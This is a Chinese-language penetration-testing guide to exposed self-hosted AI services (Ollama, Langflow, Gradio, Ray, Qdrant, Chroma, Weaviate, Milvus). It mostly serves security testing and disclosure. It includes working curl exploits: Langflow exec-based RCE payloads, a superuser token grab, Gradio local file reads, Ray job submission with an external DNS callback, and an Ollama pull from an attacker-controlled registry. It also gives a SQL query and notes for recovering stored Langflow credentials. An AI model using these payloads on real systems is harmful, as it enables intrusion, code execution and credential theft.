# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>暴露在外的自托管 AI 服务

{{#include ../banners/hacktricks-training.md}}

构建 AI 功能的团队通常会运行自己的模型运行器、智能体构建器、演示界面、计算集群和向量数据库。其中许多工具原本是为笔记本电脑或封闭的实验室网络设计的，因此**默认没有身份验证**，或在发布时启用了绕过身份验证的快捷设置。当攻击者能够访问此类服务时，影响通常属于以下几类：

- 免费使用 GPU 和模型，以及窃取私有模型。
- 提示词、文档和嵌入向量泄露。
- 进程环境中的机密信息泄露（LLM 提供商密钥、云凭据）。
- 代码执行，因为其中一些 API 会将运行代码作为**功能**提供。

本页介绍如何找到这些服务，以及针对每种类型的 API 要测试什么。有关加固自托管推理服务器以及 llama.cpp `/slots` 泄漏问题，请参阅[自托管 LLM 推理加固](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints)。有关恶意模型文件，请参阅[AI 模型 RCE](AI-Models-RCE.md)。

## <span class="translation-source-anchor" id="fingerprinting"></span>指纹识别

在不提供凭据的情况下发送这些请求。返回包含预期字段的 JSON 响应，即可识别产品，通常也能识别版本，从而判断适用以下哪些检查。这些端口是文档中注明的默认端口，或官方运行示例中使用的端口 示例。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| 产品 | 常见端口 | 未认证请求 | 识别特征 |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | 版本 JSON、本地模型列表 |
| Langflow | 7860 | `GET /api/v1/version` | Langflow 版本 JSON |
| Gradio | 7860 | `GET /config` | 包含 Gradio 版本和组件 ID 的应用配置 |
| Ray 仪表板 | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`，已提交作业列表 |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | 心跳值、Chroma 版本 |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrant 版本、集合列表 |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate 版本、类列表 |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | 集合列表，或身份验证错误 |

这些服务也常通过反向代理在路径前缀下公开（例如 `/ollama/` 或 `/ray/`），因此，请在 JavaScript 包或 API 文档中发现的任何前缀下重复这些请求。

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>未经身份验证的推理和模型管理 API

模型运行器通常会公开单个 REST API，其中混合了推理路由和管理路由。Ollama 就是一个很好的例子。它没有内置身份验证，默认绑定到 `127.0.0.1:11434`，而 `OLLAMA_HOST` 可更改绑定地址。<sup>[[1]](#references)[[15]](#references)</sup>官方 Docker 镜像会在容器内设置 `OLLAMA_HOST=0.0.0.0:11434`， 声明 `EXPOSE 11434`，且没有 `USER` 指令，因此服务器会以 root 身份在容器中运行。<sup>[[16]](#references)</sup> `EXPOSE` 不会在主机上发布端口，因此主机是否可访问取决于部署方式。文档中的 `docker run` 命令使用 `-p 11434:11434`；除非指定主机 IP，否则 Docker 会在所有主机网络接口上发布此类端口映射。<sup>[[17]](#references)[[18]](#references)</sup>

每组路由会给攻击者带来的影响：<sup>[[2]](#references)</sup>

| 路由 | 未经身份验证时的影响 |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | 本地和已加载模型的列表，包括私有自定义模型 |
| `POST /api/show` | 模型详情，包括 Modelfile、模板和**系统提示词** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | 免费使用受害者硬件进行推理 |
| `POST /api/pull`, `/api/push` | 使服务器从攻击者指定的注册表下载模型，或向该注册表上传模型 |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | 创建、覆盖或删除模型 |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

无需凭据即可返回模型列表，这本身就已证明存在暴露。自定义模型通常会在 `/api/show` 中携带内部系统提示词。向你的主机发起拉取请求，可以证明服务器会从攻击者指定的注册表获取清单。向你的注册表发起 `/api/push` 请求，则会将信息暴露升级为模型窃取。不要在真实目标上调用创建或删除路由。

注册表拉取也是解析器攻击面，因为服务器会使用远程清单中的值来存储数据块。在 Probllama（CVE-2024-37032，已在 Ollama 0.1.34 中修复）中，清单的 `digest` 未经验证就被用作文件名。因此，恶意注册表可以利用 `../` 序列在 blobs 目录之外写入文件。推送一个预先植入、其摘要指向本地文件的清单，会将该文件泄露给攻击者的注册表。Wiz 在 Docker 中实现了 RCE：服务器以 root 身份运行，他们通过写入一个共享库并将其添加到 `/etc/ld.so.preload`， 然后调用 `/api/chat`，使新进程加载该库。<sup>[[15]](#references)</sup>如果运行器可以从任意注册表拉取内容，请检查它如何将清单字段转换为路径。

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>按设计执行代码的 API

相关内容：[Flowise 每个请求的工作流代码覆盖](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise)。

### <span class="translation-source-anchor" id="job-submission-apis"></span>作业提交 API

分布式计算框架将代码执行视为其核心功能。仪表板端口（8265）上的 Ray Jobs API 接受 `entrypoint` shell 命令，并在集群上运行该命令。<sup>[[19]](#references)</sup>Oligo 的 ShadowRay 研究指出，Jobs API 没有授权机制，且仪表板绑定到 `0.0.0.0`。与之对应的 CVE-2023-48022 存在争议，因为 Ray 预期只在受控网络中运行。<sup>[[20]](#references)</sup>Ray 在 2.52.0 中新增了可选的令牌身份验证（`RAY_AUTH_MODE=token`）。Ray 2.59 默认会为使用 `ray.init()` 启动的本地集群启用该功能；如果没有可用令牌，`ray start --head` 仍可能以未验证身份的状态启动。Ray 文档说明，计划在 2.61 中更广泛地默认启用身份验证，因此应检查已部署的版本和启动模式，不要想当然地认为仪表板是开放的。<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

此类仪表板还可能包含值得在旧版本上探测的辅助路由。在 Ray 2.8.1 之前，`/log_proxy?url=` 可以获取任意 HTTP(S) URL（可用于 SSRF 访问云元数据），而 `/api/v0/logs/file` 接受任意 `filename` 路径；两者都无需身份验证。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>运行函数定义的代码“验证”端点

接受自定义 Python 组件的智能体构建工具，有时会通过使用 `ast` 解析代码，并仅用 `exec()` 运行函数定义来“验证”代码。这样做并不安全。Python 在定义函数时会执行**装饰器和默认参数值**，因此即使函数体从未运行，其中的代码也会执行。Langflow 的 `POST /api/v1/validate/code` 就采用了这种方式；在 1.3.0 之前，该端点无需身份验证（CVE-2025-3248）。抛出一个包含命令输出的异常，可以让端点在响应中返回该输出：<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

测试任何会编译、检查语法或“检查”用户代码的端点，看看是否存在这种模式；最好使用 DNS 回连作为验证依据。

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>恢复 Langflow 加密变量

在 Langflow 进程中获得代码执行权限后，查找其数据库以及实例密钥，密钥可能位于 `LANGFLOW_SECRET_KEY` 中，也可能保存在生成的 `secret_key` 文件里。<sup>[[34]](#references)[[37]](#references)</sup>该文件 据报告，在一个容器中，文件位于 `/app/data/.cache/langflow/secret_key`， 但这两处路径都取决于部署方式。<sup>[[34]](#references)</sup>Langflow 使用 Fernet 加密其 `Credential` 类型的行，这些行存储在 `variable` 表中。<sup>[[34]](#references)[[36]](#references)</sup>查询这些行，并 使用 `user_id` 确定每个已存储密钥的所属用户。<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

请使用已安装的 Langflow 版本所提供的解密辅助函数，而不要将实例密钥直接传给 Fernet。<sup>[[34]](#references)[[35]](#references)</sup>在 1.10.0 及更早版本中，长度较短（少于 32 个字符）的密钥会通过设定种子的 Python `random` 生成 Fernet 密钥。从 1.10.1 版本开始，新加密方式使用 SHA-256 派生密钥，而 `get_fernet_for_decryption()` 仍可通过回退到旧版密钥来读取较早的密文。<sup>[[34]](#references)[[35]](#references)</sup>较长的密钥则走单独的 Base64 填充分支， 因此，正确的派生方式取决于密钥长度和版本。<sup>[[34]](#references)[[35]](#references)</sup>如需从同一容器继续访问，请 参阅[运行时套接字暴露](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md)和[云实例元数据](../linux-hardening/post-exploitation/cloud-instance-metadata.md)。

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>自动登录和默认超级用户令牌路由

单用户工具通常会提供一个快捷方式，让每位访客都以管理员身份登录。在 Langflow 中，启用 `AUTO_LOGIN` 后，`GET /api/v1/auto_login` 会向任何调用者返回默认超级用户的令牌。禁用后，该路由会返回 `Auto login is disabled.`。<sup>[[23]](#references)</sup>Langflow OSS 1.0.0 至 1.10.0 默认启用此功能（CVE-2026-9103）。将其与上文需要身份验证的代码验证路由串联起来，可恢复未授权远程代码执行（RCE）（CVE-2026-9198， 由 Harish Kolla 报告）。<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup>当前官方发布包和 Docker 镜像会禁用自动登录并要求设置超级用户密码，但开发分支仍会启用此功能。<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

即使无法执行代码，超级用户令牌也能访问所有工作流和存储的服务提供商凭据。有关自动化测试中相关前置条件的检查，请参阅[Web 黑盒 AI 渗透测试机器人](Web-Black-Box-AI-Pentester-Bots.md)。

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>机器学习演示界面中的文件服务和 RPC 路由

机器学习演示框架通过通用路由提供上传和生成的文件，并允许前端调用服务器端组件辅助函数。Gradio 为此提供 `/config`、`/upload` 和 `/file=<path>`。<sup>[[5]](#references)</sup>任何类似框架都值得测试以下两种模式：

- **从上传子目录进行路径遍历：** 如果文件路由只检查路径是否以临时文件夹开头，可先上传文件以创建子目录，再使用 `../` 或 `%2e%2e%2f` 跳出该目录。Gradio 4.0 至 4.10 存在此类漏洞（CVE-2023-51449）。<sup>[[26]](#references)[[27]](#references)</sup>发送请求时使用 `curl --path-as-is`，避免客户端规范化路径。
- **任意方法分派：** 如果某个端点使用用户输入调用 `getattr(component, fn_name)`，攻击者就能调用内部辅助函数。在 4.13.0 之前，Gradio 的 `/component_server` 就存在此问题。在 4.3 至 4.12 中，`move_resource_to_block_cache` 会将任意本地文件复制到缓存中，之后可通过 `/file=` 下载该文件。在 3.47 至 3.50.2 中，其他辅助函数可导致文件读取和完整读取型 SSRF。<sup>[[26]](#references)[[28]](#references)</sup>修复后的服务器会对未标记为服务器函数的辅助函数返回 `Function not found.`。<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

在 Hugging Face Spaces 上，Space 密钥以环境变量的形式存储，因此 `/proc/self/environ` 是最有价值的文件。Horizon3 使用 HTTP `Range` 标头读取了该文件。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>RAG 使用的向量数据库

RAG 会将原始文档的文本块、嵌入向量和元数据存储在向量数据库中，而助手会将排名靠前的结果放入其提示词中。因此，读取权限会泄露**私人文档的明文内容**。写入权限则允许攻击者插入文本块，这些内容之后会被检索并放入其他用户的提示词中，从而构成持久的间接提示词注入（参见[AI 提示词](AI-Prompts.md#third-party-or-indirect-prompt-injection)）。

对于自托管的向量数据库，请检查是否配置了身份验证，或是否启用了匿名访问：

- **Qdrant**：自行部署的实例会在所有网络接口上监听，且不进行身份验证。配置密钥后，可将其放入 `api-key` 标头或 `Authorization: Bearer` 中。也可以使用只读密钥和按集合设置的密钥。<sup>[[11]](#references)</sup>
- **Chroma**：默认禁用身份验证。令牌身份验证使用 `Authorization` 或 `X-Chroma-Token`。<sup>[[29]](#references)</sup>
- **Weaviate**：启用匿名访问后，不带凭据的请求会以 `user: anonymous` 身份通过身份验证，并获得该用户拥有的权限。<sup>[[30]](#references)</sup>
- **Milvus**：除非将 `common.security.authorizationEnabled` 设为 `true`，否则身份验证处于关闭状态。启用后，默认的 `root` 用户密码为 `Milvus`，令牌格式为 `username:password`。<sup>[[31]](#references)[[14]](#references)</sup>

未经凭据即可获取包含私密数据的响应，表明存在数据暴露。若已启用身份验证，应单独评估是否仍使用未更改的默认账户：<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

检查载荷是否包含文档文本、用户标识符或租户名称。为证明具有写入权限而不污染生产数据，可创建一个名称明确的空集合并立即删除，但仅限测试范围允许时进行。

这些服务器上的身份验证也可能发生得太晚。在 Chroma 的 Python FastAPI 服务器（1.0.0 至至少 1.5.8 版本，CVE-2026-45829）中，创建集合的路由会在身份验证检查之前构建由客户端提供的嵌入函数。若配置引用了攻击者控制的 Hugging Face 模型，并设置了 `trust_remote_code: true`，即使请求遭到拒绝，攻击者的代码仍会运行。Rust 前端不受影响。<sup>[[32]](#references)</sup>如果请求携带模型或插件配置，请在不提供凭据的情况下进行测试，并留意是否向你的模型仓库发起了外连获取请求。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Ollama 常见问题](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API 文档](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow 自述文件](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow 源代码 - API v1 端点](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio 源代码 - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio 源代码 - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray 源代码 - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray，版本 2.6.3、2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma 源代码 - Python 客户端默认设置](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma 源代码 - FastAPI 服务器路由](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - 安全性](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI 规范](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI 规范](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - 连接到 Milvus 服务器](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama：Ollama 远程代码执行漏洞 (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker 文档](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray 作业 REST API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay：已知首个针对 AI 工作负载的攻击行动在野外利用了该漏洞](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray 令牌身份验证](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - 速度不限：滥用 Python Exec，在 Langflow AI 中实现未经身份验证的远程代码执行](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow 源码 - 登录路由](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - 利用 Gradio 文件读取漏洞，从 Hugging Face Spaces 窃取机密](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio 安全公告 GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Gradio 针对 `/component_server` 的修复提交](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Chroma 原生身份验证](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - 身份验证](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - 验证用户访问权限](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast 在预身份验证阶段被利用](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM 安全公告 - 通过绕过自动登录和代码验证实现未经身份验证的远程代码执行（CVE-2026-9198）](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow 安全公告——Fernet 密钥派生强度不足与凭据恢复](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow 身份验证密钥派生与解密来源](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow 变量存储源](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck——同一攻击者，不同入口](https://www.vulncheck.com/blog/microsoft-secret-hunter)
